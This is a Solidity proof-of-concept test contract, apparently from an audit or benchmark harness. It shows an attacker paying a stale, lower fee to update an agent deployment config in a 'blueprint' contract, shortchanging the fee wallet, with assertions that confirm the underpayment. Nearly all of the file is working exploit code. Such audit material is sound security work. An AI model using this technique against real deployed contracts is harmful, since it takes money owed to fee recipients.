// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9101_L03_r1 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    address constant WORKER = address(0x1234);
    uint256 constant STALE_COST = 100e18;
    uint256 constant FAIR_COST = 1000e18;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xA11CE);
        _attacker(attacker);
        _victim(FEE_WALLET);
        _measureToken(address(mockToken));

        // Owner sets up payment token and costs
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), STALE_COST);

        // Attacker acquires tokens and approves
        mockToken.mint(attacker, FAIR_COST);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Attacker creates agent (deployment request) to own a requestID
        bytes32 projectId = keccak256("stale-fee-project");
        string memory base64Proposal = "proposal";
        string memory serverURL = "server";
        vm.prank(attacker);
        blueprint.createAgentWithToken(projectId, base64Proposal, WORKER, serverURL, address(mockToken));
        bytes32 requestID = blueprint.getLatestDeploymentRequestID(attacker);

        // Attacker updates config, paying stale cost
        string memory updatedConfig = "updated";
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfig(address(mockToken), projectId, requestID, updatedConfig);

        uint256 feeReceived = mockToken.balanceOf(FEE_WALLET);
        // The fee charged is the stale cost, which is less than the fair cost after price crash
        assertEq(feeReceived, STALE_COST, "fee should equal stale cost");
        assertLt(feeReceived, FAIR_COST, "underpayment: fee less than fair cost");
    }
}
